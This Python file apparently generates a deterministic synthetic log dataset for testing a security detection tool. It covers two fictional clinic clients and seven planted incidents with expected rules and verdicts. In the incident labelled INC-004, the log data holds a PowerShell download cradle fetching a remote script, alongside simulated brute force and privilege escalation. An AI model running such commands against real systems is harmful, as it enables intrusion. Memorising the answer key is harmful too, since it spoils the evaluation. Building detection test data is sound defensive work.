"""Deterministic 20,000-event sample generator.

The dataset has two managed-service clients, five hosts, three days of logs and
seven planted incidents. One incident is deliberately benign so the accuracy run
can measure a false-positive decision as well as true positives.

Output layout is described in ``manifest.json`` and the evidence is listed in
``ground_truth.json`` (stable event UIDs, not row numbers).
"""

from __future__ import annotations

import hashlib
import json
import random
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from pathlib import Path
from zoneinfo import ZoneInfo

from app.ingest.linux import parse_linux
from app.ingest.uid import event_uid
from app.ingest.windows import parse_windows

SECURITY_PROVIDER = "Microsoft-Windows-Security-Auditing"


@dataclass(slots=True)
class GeneratedEvent:
    sort_ts: datetime
    client: str
    kind: str
    raw: str


@dataclass(slots=True)
class PlantedIncident:
    id: str
    client: str
    title: str
    expected_rule: str
    expected_verdict: str
    expected_severity: str
    events: list[GeneratedEvent]
    notes: str
    benign: bool = False


def generate_sample(
    out_dir: str | Path,
    *,
    seed: int = 7,
    total_events: int = 20000,
    days: int = 3,
    end_local: datetime | None = None,
    tz: ZoneInfo | None = None,
) -> dict:
    tz = tz or ZoneInfo("Asia/Kolkata")
    rng = random.Random(seed)
    end_local = end_local or datetime.now(tz).replace(microsecond=0)
    start_local = end_local - timedelta(days=days)
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)

    incidents = _planted_incidents(end_local, tz)
    planted_events = sum((incident.events for incident in incidents), [])
    background_target = max(0, total_events - len(planted_events))

    hosts = [
        ("northwind", "nw-web01", "linux_auth", 0.11, _linux_auth),
        ("northwind", "nw-web01", "linux_syslog", 0.05, _linux_syslog),
        ("northwind", "nw-db01", "linux_auth", 0.07, _linux_auth),
        ("northwind", "nw-db01", "linux_syslog", 0.04, _linux_syslog),
        ("northwind", "NW-DC01", "windows_security_json", 0.215, _windows_events),
        ("northwind", "NW-WS02", "windows_security_json", 0.215, _windows_events),
        ("riverside", "RS-APP01", "linux_auth", 0.08, _linux_auth),
        ("riverside", "RS-APP01", "linux_syslog", 0.04, _linux_syslog),
        ("riverside", "RS-FS01", "windows_security_json", 0.18, _windows_events),
    ]

    counts = _allocate(background_target, [host[3] for host in hosts])
    background: list[GeneratedEvent] = []
    for (client, host, kind, _share, builder), count in zip(hosts, counts):
        background.extend(
            builder(client, host, kind, count, start_local, end_local, rng)
        )

    by_file: dict[tuple[str, str], list[GeneratedEvent]] = {}
    for event in background + planted_events:
        by_file.setdefault((event.client, event.kind), []).append(event)

    names = {
        ("northwind", "linux_auth"): "northwind-linux-auth.log",
        ("northwind", "linux_syslog"): "northwind-linux-syslog.log",
        ("northwind", "windows_security_json"): "northwind-windows-security.jsonl",
        ("riverside", "linux_auth"): "riverside-linux-auth.log",
        ("riverside", "linux_syslog"): "riverside-linux-syslog.log",
        ("riverside", "windows_security_json"): "riverside-windows-security.jsonl",
    }
    files = []
    total_written = 0
    for (client, kind), events in sorted(by_file.items()):
        events.sort(key=lambda event: event.sort_ts)
        filename = names[(client, kind)]
        path = out / filename
        body = "\n".join(event.raw for event in events) + "\n"
        path.write_text(body, encoding="utf-8", newline="\n")
        total_written += len(events)
        files.append(
            {
                "path": filename,
                "kind": kind,
                "events": len(events),
                "sha256": hashlib.sha256(body.encode("utf-8")).hexdigest(),
            }
        )

    incident_records = []
    for incident in incidents:
        uids = []
        for event in incident.events:
            parsed = (
                parse_linux(event.raw, tz)
                if event.kind.startswith("linux")
                else parse_windows(event.raw, tz)
            )
            if not parsed.events:
                raise RuntimeError(f"generated line failed to parse: {event.raw[:200]}")
            parsed_event = parsed.events[0]
            uids.append(
                event_uid(incident.client, event.kind, parsed_event.ts.isoformat(), event.raw)
            )
        incident_records.append(
            {
                "id": incident.id,
                "client": incident.client,
                "title": incident.title,
                "expected_rule": incident.expected_rule,
                "expected_verdict": incident.expected_verdict,
                "expected_severity": incident.expected_severity,
                "event_count": len(incident.events),
                "first_seen": min(event.sort_ts for event in incident.events).isoformat(),
                "last_seen": max(event.sort_ts for event in incident.events).isoformat(),
                "planted_uids": uids,
                "notes": incident.notes,
                "benign": incident.benign,
            }
        )

    manifest = {
        "version": 1,
        "generated_at": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        "seed": seed,
        "days": days,
        "total_events": total_written,
        "clients": [
            {
                "slug": "northwind",
                "name": "Northwind Dental",
                "note": "Three-office dental group; Linux web and database hosts plus two Windows endpoints.",
                "files": [item for item in files if item["path"].startswith("northwind")],
            },
            {
                "slug": "riverside",
                "name": "Riverside Clinic",
                "note": "Small clinic; one Linux application host and one Windows file server.",
                "files": [item for item in files if item["path"].startswith("riverside")],
            },
        ],
    }
    (out / "manifest.json").write_text(
        json.dumps(manifest, indent=2) + "\n", encoding="utf-8"
    )
    ground_truth = {
        "version": 1,
        "generated_at": manifest["generated_at"],
        "total_events": total_written,
        "incidents": incident_records,
    }
    (out / "ground_truth.json").write_text(
        json.dumps(ground_truth, indent=2) + "\n", encoding="utf-8"
    )
    return manifest


def _allocate(total: int, weights: list[float]) -> list[int]:
    counts = [int(total * weight) for weight in weights]
    counts[-1] += total - sum(counts)
    return counts


def _timeline(start: datetime, end: datetime, count: int, rng: random.Random):
    span = (end - start).total_seconds()
    for index in range(count):
        yield start + timedelta(seconds=span * (index + rng.random()) / max(count, 1))


def _linux_auth(
    client: str,
    host: str,
    kind: str,
    count: int,
    start: datetime,
    end: datetime,
    rng: random.Random,
) -> list[GeneratedEvent]:
    users = ["deploy", "m.patel", "backup", "j.okafor"] if client == "northwind" else ["deploy", "j.okafor", "it.admin"]
    internal_ip = "10.20.1" + (".21" if host.endswith("1") else ".31")
    noise_ip = "10.20.7" + (".51" if host.endswith("1") else ".61")
    events: list[GeneratedEvent] = []
    choices = [
        ("accepted", 55),
        ("sudo", 18),
        ("disconnect", 9),
        ("pam", 8),
        ("su", 5),
        ("ssh_generic", 4),
        ("failed", 1),
    ]
    for index, ts in enumerate(_timeline(start, end, count, rng)):
        pid = 2000 + rng.randrange(7000)
        user = rng.choice(users)
        if index % 157 == 0:
            kind_name = "failed"
        else:
            kind_name = _weighted(choices, rng)
        if kind_name == "accepted":
            ip = internal_ip
            method = "password" if rng.random() < 0.7 else "publickey"
            line = (
                f"{_syslog_time(ts)} {host} sshd[{pid}]: Accepted {method} for {user} "
                f"from {ip} port {40000 + rng.randrange(20000)} ssh2"
            )
        elif kind_name == "failed":
            line = (
                f"{_syslog_time(ts)} {host} sshd[{pid}]: Failed password for invalid user "
                f"{rng.choice(['admin', 'test', 'oracle', 'ubuntu'])} from {noise_ip} port "
                f"{40000 + rng.randrange(20000)} ssh2"
            )
        elif kind_name == "sudo":
            line = (
                f"{_syslog_time(ts)} {host} sudo: {user} : TTY=pts/0 ; PWD=/home/{user} ; "
                f"USER=root ; COMMAND=/usr/bin/systemctl status nginx"
            )
        elif kind_name == "disconnect":
            line = (
                f"{_syslog_time(ts)} {host} sshd[{pid}]: Disconnected from user {user} "
                f"{internal_ip} port {40000 + rng.randrange(20000)}"
            )
        elif kind_name == "pam":
            line = (
                f"{_syslog_time(ts)} {host} sshd[{pid}]: pam_unix(sshd:session): session "
                f"opened for user {user} by (uid=0)"
            )
        elif kind_name == "su":
            line = f"{_syslog_time(ts)} {host} su: Successful su for {user} by root"
        else:
            line = (
                f"{_syslog_time(ts)} {host} sshd[{pid}]: Connection closed by authenticating "
                f"user {user} {internal_ip} port {40000 + rng.randrange(20000)}"
            )
        events.append(GeneratedEvent(ts, client, kind, line))
    return events


def _linux_syslog(
    client: str,
    host: str,
    kind: str,
    count: int,
    start: datetime,
    end: datetime,
    rng: random.Random,
) -> list[GeneratedEvent]:
    choices = [("cron", 45), ("systemd", 30), ("kernel", 15), ("postfix", 10)]
    events: list[GeneratedEvent] = []
    for ts in _timeline(start, end, count, rng):
        pid = 500 + rng.randrange(5000)
        flavour = _weighted(choices, rng)
        if flavour == "cron":
            line = (
                f"{_syslog_time(ts)} {host} CRON[{pid}]: (root) CMD "
                f"(/usr/local/bin/backup.sh --quiet)"
            )
        elif flavour == "systemd":
            line = (
                f"{_syslog_time(ts)} {host} systemd[1]: Started Session "
                f"{rng.randrange(100, 9999)} of user {rng.choice(['deploy', 'm.patel'])}."
            )
        elif flavour == "kernel":
            line = (
                f"{_syslog_time(ts)} {host} kernel: [{rng.uniform(1000, 900000):.6f}] "
                f"eth0: link up, 1000 Mbps, full duplex"
            )
        else:
            line = (
                f"{_syslog_time(ts)} {host} postfix/smtpd[{pid}]: connect from "
                f"mail.{client}.example[10.20.2.{rng.randrange(2, 200)}]"
            )
        events.append(GeneratedEvent(ts, client, kind, line))
    return events


WINDOWS_PROCESSES = [
    ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "explorer.exe", "--profile-directory=Default"),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "explorer.exe", ""),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "explorer.exe", ""),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "explorer.exe", ""),
    ("C:\\Program Files\\Microsoft Teams\\current\\Teams.exe", "explorer.exe", ""),
    ("C:\\Windows\\System32\\svchost.exe", "services.exe", "-k netsvcs"),
    ("C:\\Windows\\System32\\lsass.exe", "wininit.exe", ""),
    ("C:\\Windows\\explorer.exe", "userinit.exe", ""),
    ("C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe", "explorer.exe", "/background"),
]


def _windows_events(
    client: str,
    host: str,
    kind: str,
    count: int,
    start: datetime,
    end: datetime,
    rng: random.Random,
) -> list[GeneratedEvent]:
    users = (
        ["a.singh", "m.patel", "helpdesk", "j.okafor"]
        if client == "northwind"
        else ["j.okafor", "it.admin", "r.nair"]
    )
    internal_ip = "10.20.1" + (".41" if host.endswith("1") else ".42")
    noise_ip = "10.20.6" + (".71" if host.endswith("1") else ".72")
    events: list[GeneratedEvent] = []
    choices = [("process", 60), ("logon", 18), ("logoff", 16), ("privilege", 5), ("failed", 1)]
    for index, ts in enumerate(_timeline(start, end, count, rng)):
        user = rng.choice(users)
        if index % 389 == 0:
            flavour = "failed"
        else:
            flavour = _weighted(choices, rng)
        if flavour == "process":
            image, parent, arguments = rng.choice(WINDOWS_PROCESSES)
            data = {
                "NewProcessName": image,
                "CommandLine": f'"{image}" {arguments}'.strip(),
                "ParentProcessName": f"C:\\Windows\\{parent}" if not parent.startswith("C:") else parent,
                "SubjectUserName": user,
            }
            record = _win_record(ts, host, 4688, data)
        elif flavour == "logon":
            record = _win_record(
                ts,
                host,
                4624,
                {
                    "TargetUserName": user,
                    "IpAddress": internal_ip,
                    "LogonType": rng.choice(["2", "3"]),
                    "SubjectUserName": user,
                },
            )
        elif flavour == "logoff":
            record = _win_record(ts, host, 4634, {"TargetUserName": user})
        elif flavour == "privilege":
            record = _win_record(ts, host, 4672, {"SubjectUserName": "helpdesk" if client == "northwind" else "it.admin"})
        else:
            record = _win_record(
                ts,
                host,
                4625,
                {
                    "TargetUserName": "svc_backup",
                    "IpAddress": noise_ip,
                    "LogonType": "4",
                    "Status": "0xc000006d",
                    "SubjectUserName": "SYSTEM",
                },
            )
        events.append(GeneratedEvent(ts, client, kind, record))
    return events


def _win_record(ts: datetime, host: str, event_id: int, data: dict) -> str:
    return json.dumps(
        {
            "EventID": event_id,
            "TimeCreated": ts.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "Computer": host,
            "ProviderName": SECURITY_PROVIDER,
            "Channel": "Security",
            "EventData": data,
        },
        sort_keys=True,
        ensure_ascii=False,
    )


def _syslog_time(ts: datetime) -> str:
    # RFC 3164: the day is space padded, the clock is zero padded.
    return f"{ts.strftime('%b')} {ts.day:2d} {ts.strftime('%H:%M:%S')}"


def _weighted(choices: list[tuple[str, int]], rng: random.Random) -> str:
    total = sum(weight for _, weight in choices)
    pick = rng.uniform(0, total)
    upto = 0
    for value, weight in choices:
        upto += weight
        if pick <= upto:
            return value
    return choices[-1][0]


def _linux_line(ts: datetime, host: str, message: str) -> str:
    return f"{ts.strftime('%b %d %H:%M:%S')} {host} {message}"


def _planted_incidents(end_local: datetime, tz: ZoneInfo) -> list[PlantedIncident]:
    incidents: list[PlantedIncident] = []

    # 1. Northwind: SSH brute force followed by a successful login.
    t0 = end_local - timedelta(hours=2)
    events: list[GeneratedEvent] = []
    for index in range(12):
        ts = t0 + timedelta(seconds=35 * index + (index * index) % 7)
        events.append(
            GeneratedEvent(
                ts,
                "northwind",
                "linux_auth",
                _linux_line(
                    ts,
                    "nw-web01",
                    f"sshd[{2400 + index}]: Failed password for invalid user "
                    f"{['admin', 'test', 'oracle', 'ubuntu'][index % 4]} from 198.51.100.23 "
                    f"port {51000 + index} ssh2",
                ),
            )
        )
    success_ts = t0 + timedelta(minutes=8)
    events.append(
        GeneratedEvent(
            success_ts,
            "northwind",
            "linux_auth",
            _linux_line(success_ts, "nw-web01", "sshd[2451]: Accepted password for deploy from 198.51.100.23 port 54322 ssh2"),
        )
    )
    events.append(
        GeneratedEvent(
            success_ts + timedelta(minutes=2),
            "northwind",
            "linux_auth",
            _linux_line(
                success_ts + timedelta(minutes=2),
                "nw-web01",
                "sudo: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash",
            ),
        )
    )
    incidents.append(
        PlantedIncident(
            id="INC-001",
            client="northwind",
            title="SSH brute force followed by a successful login",
            expected_rule="lnx-ssh-bruteforce-success",
            expected_verdict="true_positive",
            expected_severity="high",
            events=events,
            notes="Twelve failed passwords for invalid users from 198.51.100.23, then a successful login as deploy and a root shell.",
        )
    )

    # 2. Northwind: Windows brute force followed by a successful logon.
    t0 = end_local - timedelta(hours=4)
    events = []
    brute_users = ["administrator", "admin", "a.singh", "helpdesk"]
    for index in range(9):
        ts = t0 + timedelta(seconds=40 * index)
        events.append(
            GeneratedEvent(
                ts,
                "northwind",
                "windows_security_json",
                _win_record(
                    ts,
                    "NW-DC01",
                    4625,
                    {
                        "TargetUserName": brute_users[index % len(brute_users)],
                        "IpAddress": "203.0.113.77",
                        "LogonType": "3",
                        "Status": "0xc000006d",
                    },
                ),
            )
        )
    success_ts = t0 + timedelta(minutes=7)
    events.append(
        GeneratedEvent(
            success_ts,
            "northwind",
            "windows_security_json",
            _win_record(
                success_ts,
                "NW-DC01",
                4624,
                {"TargetUserName": "a.singh", "IpAddress": "203.0.113.77", "LogonType": "3"},
            ),
        )
    )
    incidents.append(
        PlantedIncident(
            id="INC-002",
            client="northwind",
            title="Windows brute force followed by a successful logon",
            expected_rule="win-bruteforce-success",
            expected_verdict="true_positive",
            expected_severity="high",
            events=events,
            notes="Nine failed logons from 203.0.113.77, then a successful network logon as a.singh.",
        )
    )

    # 3. Northwind: new account added to local Administrators.
    t0 = end_local - timedelta(hours=6)
    events = [
        GeneratedEvent(
            t0,
            "northwind",
            "windows_security_json",
            _win_record(
                t0,
                "NW-DC01",
                4720,
                {"TargetUserName": "svc_update", "SubjectUserName": "helpdesk", "LogonType": "2"},
            ),
        ),
        GeneratedEvent(
            t0 + timedelta(minutes=2),
            "northwind",
            "windows_security_json",
            _win_record(
                t0 + timedelta(minutes=2),
                "NW-DC01",
                4732,
                {
                    "MemberName": "svc_update",
                    "TargetUserName": "Administrators",
                    "SubjectUserName": "helpdesk",
                },
            ),
        ),
    ]
    incidents.append(
        PlantedIncident(
            id="INC-003",
            client="northwind",
            title="New account added to local Administrators",
            expected_rule="win-admin-group-add",
            expected_verdict="true_positive",
            expected_severity="high",
            events=events,
            notes="helpdesk created svc_update and immediately added it to Administrators.",
        )
    )

    # 4. Northwind: Word spawns an encoded PowerShell download.
    t0 = end_local - timedelta(hours=27)
    events = [
        GeneratedEvent(
            t0,
            "northwind",
            "windows_security_json",
            _win_record(
                t0,
                "NW-WS02",
                4688,
                {
                    "NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
                    "ParentProcessName": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                    "SubjectUserName": "m.patel",
                },
            ),
        ),
        GeneratedEvent(
            t0 + timedelta(seconds=50),
            "northwind",
            "windows_security_json",
            _win_record(
                t0 + timedelta(seconds=50),
                "NW-WS02",
                4688,
                {
                    "NewProcessName": "C:\\Windows\\System32\\cmd.exe",
                    "CommandLine": "cmd.exe /c powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/p.ps1')",
                    "ParentProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "SubjectUserName": "m.patel",
                },
            ),
        ),
    ]
    incidents.append(
        PlantedIncident(
            id="INC-004",
            client="northwind",
            title="Word spawned hidden encoded PowerShell that downloads a script",
            expected_rule="win-suspicious-powershell",
            expected_verdict="true_positive",
            expected_severity="high",
            events=events,
            notes="WINWORD.EXE spawned a hidden encoded PowerShell command, which in turn launched a download cradle.",
        )
    )

    # 5. Riverside: user created and immediately granted sudo.
    t0 = end_local - timedelta(hours=30)
    events = [
        GeneratedEvent(
            t0,
            "riverside",
            "linux_auth",
            _linux_line(
                t0,
                "RS-APP01",
                "useradd[731]: new user: name=backupops, UID=1002, GID=1002, home=/home/backupops, shell=/bin/bash",
            ),
        ),
        GeneratedEvent(
            t0 + timedelta(minutes=1),
            "riverside",
            "linux_auth",
            _linux_line(
                t0 + timedelta(minutes=1),
                "RS-APP01",
                "usermod[742]: add 'backupops' to group 'sudo'",
            ),
        ),
        GeneratedEvent(
            t0 + timedelta(minutes=3),
            "riverside",
            "linux_auth",
            _linux_line(
                t0 + timedelta(minutes=3),
                "RS-APP01",
                "sudo: backupops : TTY=pts/1 ; PWD=/home/backupops ; USER=root ; COMMAND=/bin/bash -c id",
            ),
        ),
    ]
    incidents.append(
        PlantedIncident(
            id="INC-005",
            client="riverside",
            title="New Linux account created with sudo rights",
            expected_rule="lnx-new-sudo-user",
            expected_verdict="true_positive",
            expected_severity="high",
            events=events,
            notes="backupops was created and added to sudo, then opened a root shell.",
        )
    )

    # 6. Riverside: security log cleared.
    t0 = end_local - timedelta(hours=50)
    events = [
        GeneratedEvent(
            t0,
            "riverside",
            "windows_security_json",
            _win_record(
                t0,
                "RS-FS01",
                1102,
                {"SubjectUserName": "it.admin", "SubjectDomainName": "RIVERSIDE"},
            ),
        ),
        GeneratedEvent(
            t0 + timedelta(minutes=4),
            "riverside",
            "windows_security_json",
            _win_record(
                t0 + timedelta(minutes=4),
                "RS-FS01",
                4624,
                {"TargetUserName": "it.admin", "IpAddress": "10.20.2.18", "LogonType": "2"},
            ),
        ),
    ]
    incidents.append(
        PlantedIncident(
            id="INC-006",
            client="riverside",
            title="Windows Security log cleared",
            expected_rule="win-audit-log-cleared",
            expected_verdict="true_positive",
            expected_severity="critical",
            events=events,
            notes="it.admin cleared the Security log; the record itself is the only remaining evidence.",
        )
    )

    # 7. Northwind: authorised internal scanner causing failed logons (benign control).
    t0 = end_local - timedelta(hours=20)
    events = []
    for index in range(12):
        ts = t0 + timedelta(seconds=30 * index)
        events.append(
            GeneratedEvent(
                ts,
                "northwind",
                "windows_security_json",
                _win_record(
                    ts,
                    "NW-WS02",
                    4625,
                    {
                        "TargetUserName": "svc_backup",
                        "IpAddress": "10.20.9.15",
                        "LogonType": "4",
                        "Status": "0xc000006d",
                    },
                ),
            )
        )
    incidents.append(
        PlantedIncident(
            id="INC-007",
            client="northwind",
            title="Internal vulnerability scanner produced repeated logon failures",
            expected_rule="win-failed-logon-threshold",
            expected_verdict="false_positive",
            expected_severity="medium",
            events=events,
            notes="10.20.9.15 is the authorised internal scanner in the local reputation list; the failures are expected noise, not an intrusion.",
            benign=True,
        )
    )

    return incidents
